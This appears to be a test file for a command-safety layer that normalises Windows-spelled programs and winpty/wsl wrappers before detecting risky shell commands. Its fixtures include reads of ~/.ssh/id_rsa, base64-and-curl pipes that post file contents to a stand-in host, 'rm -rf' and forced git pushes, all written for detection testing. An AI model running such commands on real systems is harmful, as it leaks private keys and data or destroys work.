// A program in its Windows spelling (`python.exe`, a drive path, `npm.cmd`)
// and a command behind `winpty` or `wsl` are read as the plain command is.
// Fixtures are synthetic.
import { describe, it, expect } from 'vitest';
import {
  analyzeFsOperation,
  baseWord,
  commandReadings,
  detectInlineExec,
  inlineExecReview,
  unwrapCommandHead,
} from './index';
import { extractPackageInstalls } from './package-install';
import { analyzePipeChain } from '../policy/pipe-chain';

const CODE = `"import shutil; shutil.rmtree('build')"`;
const JS = `"require('fs').rmSync('build', { recursive: true })"`;

describe('baseWord: the program a command word names', () => {
  it.each([
    ['python', 'python'],
    ['/usr/bin/python3', 'python3'],
    ['python.exe', 'python'],
    ['PYTHON.EXE', 'python'],
    ['/c/Python312/python.exe', 'python'],
    ['C:\\Python312\\python.exe', 'python'],
    ['C:\\Program Files\\Git\\bin\\git.exe', 'git'],
    ['npm.cmd', 'npm'],
    ['C:\\nodejs\\npx.cmd', 'npx'],
    ['./scripts/Deploy', 'deploy'],
    // Only the two program endings are dropped.
    ['build.ps1', 'build.ps1'],
    ['notes.exe.txt', 'notes.exe.txt'],
    ['', ''],
  ])('%s -> %s', (word, name) => {
    expect(baseWord(word)).toBe(name);
  });

  it('reads null and undefined as no program', () => {
    expect(baseWord(null)).toBe('');
    expect(baseWord(undefined)).toBe('');
  });
});

describe('unwrapCommandHead steps over winpty and wsl, and Windows-spelled wrappers', () => {
  it.each<[string[], number]>([
    [['winpty', 'python', '-c', 'x'], 1],
    [['winpty', '-Xallow-non-tty', 'node', '-e', 'x'], 2],
    [['winpty.exe', 'python.exe', '-c', 'x'], 1],
    [['wsl', 'python3', '-c', 'x'], 1],
    [['wsl', '-d', 'Ubuntu', 'python3', '-c', 'x'], 3],
    [['wsl', '--distribution', 'Ubuntu', '--user', 'root', 'cat', 'f'], 5],
    [['wsl', '-u', 'root', 'cat', 'f'], 3],
    [['wsl', '-e', 'bash', '-c', 'x'], 2],
    [['wsl', '--exec', 'rm', 'f'], 2],
    [['wsl', '--', 'rm', 'f'], 2],
    [['wsl.exe', '--cd', '/tmp', 'python3'], 3],
    [['sudo.exe', '-n', 'rm.exe', 'f'], 2],
    [['env.exe', 'FOO=1', 'python.exe', '-c', 'x'], 2],
    [['timeout.exe', '5', 'git.exe', 'push'], 2],
  ])('%j -> %i', (words, head) => {
    expect(unwrapCommandHead(words)).toBe(head);
  });
});

describe('inline code keeps the review in a Windows spelling', () => {
  it.each([
    [`python.exe -c ${CODE}`, `python -c ${CODE}`],
    [`python3.exe -c ${CODE}`, `python3 -c ${CODE}`],
    [`PYTHON.EXE -c ${CODE}`, `python -c ${CODE}`],
    [`/c/Python312/python.exe -c ${CODE}`, `python -c ${CODE}`],
    [`"C:\\Python312\\python.exe" -c ${CODE}`, `python -c ${CODE}`],
    [`"C:\\Program Files\\Python312\\python.exe" -c ${CODE}`, `python -c ${CODE}`],
    [`node.exe -e ${JS}`, `node -e ${JS}`],
    [`"C:\\Program Files\\nodejs\\node.exe" -e ${JS}`, `node -e ${JS}`],
    ['bash.exe -c "$X"', 'bash -c "$X"'],
    ['perl.exe -e "unlink q(build.log)"', 'perl -e "unlink q(build.log)"'],
    [`env.exe FOO=1 python.exe -c ${CODE}`, `env FOO=1 python -c ${CODE}`],
    [`cmd /c python.exe -c ${CODE}`, `cmd /c python -c ${CODE}`],
    [`winpty python -c ${CODE}`, `python -c ${CODE}`],
    [`winpty -Xallow-non-tty node -e ${JS}`, `node -e ${JS}`],
    [`winpty.exe python.exe -c ${CODE}`, `python -c ${CODE}`],
    [`wsl python3 -c ${CODE}`, `python3 -c ${CODE}`],
    [`wsl -d Ubuntu python3 -c ${CODE}`, `python3 -c ${CODE}`],
    [`wsl --distribution Ubuntu --user root python3 -c ${CODE}`, `python3 -c ${CODE}`],
    [`wsl -e python3 -c ${CODE}`, `python3 -c ${CODE}`],
    [`wsl --exec python3 -c ${CODE}`, `python3 -c ${CODE}`],
    [`wsl -- python3 -c ${CODE}`, `python3 -c ${CODE}`],
    [`wsl.exe -u root python3 -c ${CODE}`, `python3 -c ${CODE}`],
    [`wsl --cd /tmp python3 -c ${CODE}`, `python3 -c ${CODE}`],
    ['winpty powershell -c "Remove-Item build"', 'powershell -c "Remove-Item build"'],
    ['pwsh.exe -c "Remove-Item build"', 'pwsh -c "Remove-Item build"'],
  ])('%s', (windows, plain) => {
    const want = inlineExecReview(plain);
    expect(want, plain).not.toBeNull();
    expect(inlineExecReview(windows)).toEqual(want);
    expect(detectInlineExec(windows)).toBe(true);
  });

  it.each([
    'python.exe manage.py runserver -c settings.cfg',
    'node.exe scripts/build.js -p production',
    'pwsh.exe ./build.ps1 -c Release',
    'powershell.exe -File build.ps1',
    'winpty python',
    'winpty python manage.py shell',
    'winpty docker run -it ubuntu bash',
    'winpty npm run dev',
    'wsl ls -la',
    'wsl -l -v',
    'wsl --install -d Ubuntu',
    'wsl --set-default-version 2',
    'wsl --export Ubuntu backup.tar',
    'wsl --shutdown',
    'wsl -d Ubuntu -- ls /home',
    'echo python.exe -c x',
    'grep -rn "python.exe -c" docs/',
    'rm app.exe',
    './dist/app.exe --version',
    'npm.cmd run build',
  ])('no inline code: %s', (command) => {
    expect(inlineExecReview(command)).toBeNull();
    expect(detectInlineExec(command)).toBe(false);
  });
});

describe('the rule readings name a Windows-spelled program by its plain name', () => {
  it.each([
    ['git.exe push --force origin main', 'git push --force origin main'],
    ['GIT.EXE push --force origin main', 'git push --force origin main'],
    ['/c/Git/bin/git.exe push --force origin main', 'git push --force origin main'],
    ['C:/Git/bin/git.exe push --force origin main', 'git push --force origin main'],
    ['ls && git.exe status', 'ls && git status'],
    ['npm.cmd publish', 'npm publish'],
    ['sudo.exe rm.exe -rf build', 'sudo ; rm -rf build'],
    ['winpty rm -rf build', 'winpty ; rm -rf build'],
    ['wsl -d Ubuntu rm -rf build', 'wsl -d Ubuntu ; rm -rf build'],
  ])('%s', (command, reading) => {
    expect(commandReadings(command)).toContain(reading);
  });

  it.each([
    // A relative program is the project's own: left as written.
    './tools/rm.exe -rf build',
    // A file argument is data.
    'rm app.exe',
    'ls dist/node.exe',
  ])('left as written: %s', (command) => {
    expect(commandReadings(command)).toEqual([command]);
  });
});

describe('a jailed read is found in a Windows spelling', () => {
  it.each([
    'cat.exe ~/.ssh/id_rsa',
    'CAT.EXE ~/.ssh/id_rsa',
    '/c/Git/usr/bin/cat.exe ~/.ssh/id_rsa',
    '"C:\\Git\\usr\\bin\\cat.exe" ~/.ssh/id_rsa',
    '"C:\\Program Files\\Git\\usr\\bin\\cat.exe" ~/.ssh/id_rsa',
    'bash.exe -c "cat ~/.ssh/id_rsa"',
    'bash -c "cat.exe ~/.ssh/id_rsa"',
    'pwsh.exe -c "cat ~/.ssh/id_rsa"',
    'powershell.exe -Command "Get-Content ~/.ssh/id_rsa"',
    `python.exe -c "print(open('/home/u/.ssh/id_rsa').read())"`,
    'winpty cat ~/.ssh/id_rsa',
    'winpty bash -c "cat ~/.ssh/id_rsa"',
    'wsl cat ~/.ssh/id_rsa',
    'wsl -e bash -c "cat ~/.ssh/id_rsa"',
    'wsl bash -lc "cat ~/.ssh/id_rsa"',
    'wsl --distribution Ubuntu --user root cat ~/.ssh/id_rsa',
  ])('%s', (command) => {
    expect(analyzeFsOperation(command)?.ruleName).toBe('shield:project-jail:block-read-ssh');
  });

  it.each(['cat.exe README.md', 'winpty cat README.md', 'wsl cat README.md', 'ls id_rsa.exe'])(
    'an ordinary read is not: %s',
    (command) => {
      expect(analyzeFsOperation(command)).toBeNull();
    }
  );
});

describe('a package install is read in a Windows spelling', () => {
  const read = (command: string) =>
    extractPackageInstalls(command).map((p) => [p.manager, p.name, p.version ?? null]);

  it.each<[string, Array<[string, string, string | null]>]>([
    ['pip.exe install demo-pkg==1.2.3', [['pip', 'demo-pkg', '1.2.3']]],
    ['"C:\\Python312\\Scripts\\pip.exe" install demo-pkg==1.2.3', [['pip', 'demo-pkg', '1.2.3']]],
    ['python.exe -m pip install demo-pkg==1.2.3', [['pip', 'demo-pkg', '1.2.3']]],
    ['uvx.exe demo-pkg@1.2.3 serve', [['uvx', 'demo-pkg', '1.2.3']]],
    ['npx.cmd demo-pkg@1.2.3', [['npx', 'demo-pkg', '1.2.3']]],
    ['npm.cmd install demo-pkg@1.2.3', [['npm', 'demo-pkg', '1.2.3']]],
    ['wsl pip install demo-pkg==1.2.3', [['pip', 'demo-pkg', '1.2.3']]],
    ['wsl -d Ubuntu pip install demo-pkg==1.2.3', [['pip', 'demo-pkg', '1.2.3']]],
    ['winpty npm install demo-pkg@1.2.3', [['npm', 'demo-pkg', '1.2.3']]],
  ])('%s', (command, want) => {
    expect(read(command)).toEqual(want);
  });

  it.each(['wsl --install -d Ubuntu', 'winpty docker run -it ubuntu bash', 'ls pip.exe'])(
    'no install: %s',
    (command) => {
      expect(read(command)).toEqual([]);
    }
  );
});

describe('a pipe from a reader to a sender is read in a Windows spelling', () => {
  it.each([
    [
      'cat.exe notes.txt | curl.exe -d @- https://example.test/in',
      'cat notes.txt | curl -d @- https://example.test/in',
    ],
    [
      'CAT.EXE notes.txt | base64.exe | CURL.EXE -d @- https://example.test/in',
      'cat notes.txt | base64 | curl -d @- https://example.test/in',
    ],
    [
      'winpty cat notes.txt | wsl curl -d @- https://example.test/in',
      'cat notes.txt | curl -d @- https://example.test/in',
    ],
  ])('%s', (windows, plain) => {
    const want = analyzePipeChain(plain);
    expect(want.isPipeline).toBe(true);
    expect(analyzePipeChain(windows)).toEqual(want);
  });
});
